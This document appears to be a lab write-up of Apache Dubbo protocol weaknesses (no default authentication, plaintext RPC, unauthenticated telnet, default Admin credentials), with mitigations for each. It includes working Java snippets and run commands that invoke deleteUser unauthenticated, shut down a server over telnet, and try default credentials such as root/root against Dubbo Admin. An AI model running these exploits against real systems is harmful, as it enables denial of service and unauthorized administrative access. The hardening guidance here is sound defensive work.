# Protocol Security Scenario: No Default Auth, No TLS, Telnet Exposure

## Overview

Dubbo's network protocols have several inherent security gaps that are not addressed by software patches -- they are architectural and configurational issues. These include:

- **No default authentication** for service invocation
- **No TLS encryption** for RPC communication
- **Telnet interface** exposed without authentication
- **Shutdown command** accessible via telnet without authentication
- **Dubbo Admin** ships with default credentials

These issues require operational security measures rather than code-level fixes.

---

## 1. No Default Authentication for Service Invocation

### Issue

Dubbo protocol does not implement any built-in authentication mechanism. Any consumer that can reach a provider's Dubbo port can invoke any exposed method on any service. There is no:
- Token-based authentication
- Certificate-based mutual TLS
- API keys or shared secrets
- Source IP validation (built-in)

### Impact

- Any network-accessible client can invoke service methods
- There is no way to distinguish legitimate consumers from attackers at the protocol level
- Attackers can enumerate available methods and invoke them without restriction
- If a service has sensitive operations (e.g., `deleteUser`, `processPayment`, `getSensitiveData`), these are accessible to any network peer

### Attack Mechanism

```java
// Any consumer can connect and invoke services without credentials
ReferenceConfig<GenericService> ref = new ReferenceConfig<>();
ref.setInterface("com.example.internal.AdminService");
ref.setGeneric(true);
GenericService service = ref.get();
service.$invoke("deleteUser", new String[]{"java.lang.String"}, new Object[]{"targetUser"});
// No authentication required
```

### Mitigation

1. **Network segmentation**: Use firewalls to restrict Dubbo port access to known consumer IP ranges
2. **VPN/service mesh**: Run Dubbo inside a service mesh (Istio, Linkerd) that provides mTLS
3. **Application-level auth**: Implement authentication within service interfaces (e.g., pass tokens as method parameters)
4. **Dubbo filter**: Implement a custom `Filter` that checks authentication tokens in RPC attachments
5. **Token filter**: Use Dubbo's built-in token authentication:
   ```xml
   <dubbo:provider token="true" />
   <dubbo:consumer token="secret-token-value" />
   ```

---

## 2. No TLS Encryption for RPC Communication

### Issue

Dubbo's default protocol transmits all data in plaintext, including:
- Method names and parameters
- Return values and exceptions
- Serialized objects (which may contain sensitive data)
- Registry registration data

### Impact

- Man-in-the-middle attackers can read all RPC traffic
- Attackers can modify request/response data
- Sensitive data transmitted in parameters or responses is exposed
- Session hijacking is trivial on compromised networks
- Compliance violations (PCI-DSS, HIPAA, GDPR) if sensitive data is transmitted

### Mitigation

1. **Configure Dubbo TLS**: Dubbo supports SSL/TLS since 2.7.5:
   ```xml
   <dubbo:protocol name="dubbo" port="20880" ssl-enabled="true" />
   ```
2. **Service mesh**: Use a service mesh that provides transparent mTLS
3. **VPN**: Run all Dubbo traffic through an encrypted VPN tunnel
4. **Application-level encryption**: Encrypt sensitive data before passing it as parameters

---

## 3. Telnet Interface Unauthenticated Access

### Issue

Dubbo exposes a telnet interface on the configured protocol port (default 2222 for the telnet port, or on the same port as the Dubbo protocol in some configurations). This telnet interface provides shell-like access to the Dubbo server with the following commands:

| Command | Description | Security Impact |
|---------|-------------|-----------------|
| `ls` | List all services and methods | Information disclosure |
| `invoke` | Invoke any service method | Unauthorized service access |
| `status` | Check server status | Information disclosure |
| `shutdown` | Gracefully shut down Dubbo | Denial of service |
| `count` | Count service invocations | Information disclosure |
| `ps` | List active threads/connections | Information disclosure |
| `trace` | Trace service invocations | Information disclosure |

### Attack Mechanism (from `TelnetProbe`)

```java
Socket socket = new Socket("localhost", 2222);
PrintWriter writer = new PrintWriter(socket.getOutputStream(), true);
BufferedReader reader = new BufferedReader(new InputStreamReader(socket.getInputStream()));

// No authentication needed - immediately execute commands
writer.println("ls");  // List all services
writer.println("invoke org.dubbo.sec.lab.common.api.GreetingService.sayHello(\"world\")");
writer.println("shutdown");  // Kill the server!
```

### Attack Code (from `TelnetShutdownExploit`)

```java
Socket socket = new Socket(host, 2222);
PrintWriter writer = new PrintWriter(socket.getOutputStream(), true);

writer.println("shutdown");  // Sends shutdown command
// Server shuts down immediately - NO AUTHENTICATION REQUIRED
```

### Impact

- Complete denial of service via the `shutdown` command
- Unauthorized invocation of any service method via `invoke`
- Full enumeration of all deployed services and their methods
- Bypass of any network-level access controls by operating on the telnet port
- No logging of telnet commands by default

### Reproduction

```bash
# Discover telnet exposure
cd scenario-protocol/telnet-exploit
mvn clean package -DskipTests

# Probe telnet interface (read-only)
java -cp target/telnet-exploit-1.0.0.jar \
  org.dubbo.sec.lab.protocol.telnet.TelnetProbe \
  localhost 2222

# Shutdown the Dubbo server (requires --confirm)
java -cp target/telnet-exploit-1.0.0.jar \
  org.dubbo.sec.lab.protocol.telnet.TelnetShutdownExploit \
  localhost 2222 --confirm
```

### Mitigation

1. **Disable telnet**: Set `dubbo.protocol.telnet=none` in provider configuration
2. **Change telnet port**: Set a non-default port (security through obscurity, not a real fix)
3. **Network isolation**: Restrict access to the telnet port (2222)
4. **Upgrade Dubbo**: Newer versions may have telnet restrictions (check release notes)

---

## 4. Dubbo Admin Default Credentials

### Issue

Dubbo Admin is the web-based management console for Dubbo. It ships with well-known default credentials:

| Username | Password | Role |
|----------|----------|------|
| `root` | `root` | Administrator |
| `guest` | `guest` | Read-only |

These credentials are documented in the Docker Compose configuration and are the same across all default installations.

### Attack Mechanism (from `AdminDefaultCredsCheck`)

```java
String[][] creds = {
    {"root", "root"},
    {"guest", "guest"},
    {"admin", "admin"},
    {"dubbo", "dubbo"}
};

for (String[] cred : creds) {
    String auth = Base64.getEncoder().encodeToString((cred[0] + ":" + cred[1]).getBytes());
    URL url = new URL("http://localhost:38080/api/dev/version");
    HttpURLConnection conn = (HttpURLConnection) url.openConnection();
    conn.setRequestProperty("Authorization", "Basic " + auth);
    int code = conn.getResponseCode();
    if (code == 200) {
        System.out.println("LOGIN SUCCESS: " + cred[0] + "/" + cred[1]);
    }
}
```

### Impact

With admin access to Dubbo Console, an attacker can:
- View all registered services and their configurations
- Create/modify routing rules (redirect traffic to attacker-controlled endpoints)
- Adjust service weights (DDoS by setting weight to 0)
- Enable/disable services (DoS)
- View service metadata and interface definitions
- Access configuration center data
- Override dynamic configurations

### Reproduction

```bash
cd scenario-protocol/admin-creds-exploit
mvn clean package -DskipTests
java -cp target/admin-creds-exploit-1.0.0.jar \
  org.dubbo.sec.lab.protocol.admin.AdminDefaultCredsCheck \
  http://localhost:38080
```

### Mitigation

1. **Change default passwords immediately**: Set strong passwords for both `root` and `guest` accounts
2. **Use environment variables**: Set credentials via environment variables rather than default values
3. **Network isolation**: Restrict access to the Dubbo Admin port (38080)
4. **Use HTTPS**: Configure TLS for the Dubbo Admin web interface
5. **Enable authentication**: Configure Dubbo Admin to use an external identity provider
6. **Disable guest access**: Remove the guest account if read-only access is not needed

---

## Summary: Protocol Security Checklist

| Issue | Severity | Fix Type | Priority |
|-------|----------|----------|----------|
| No default auth | Critical | Operational (network/application) | High |
| No TLS | High | Configuration | High |
| Telnet no-auth | Critical | Configuration (disable telnet) | Immediate |
| Shutdown via telnet | Critical | Configuration (disable telnet) | Immediate |
| Admin default creds | Critical | Operational (change passwords) | Immediate |

## References
- Dubbo Protocol Configuration: https://dubbo.apache.org/en/docs/advanced/protocol-config/
- Dubbo Security Guide: https://dubbo.apache.org/en/docs/advanced/security/
- Dubbo Admin Configuration: https://github.com/apache/dubbo-admin
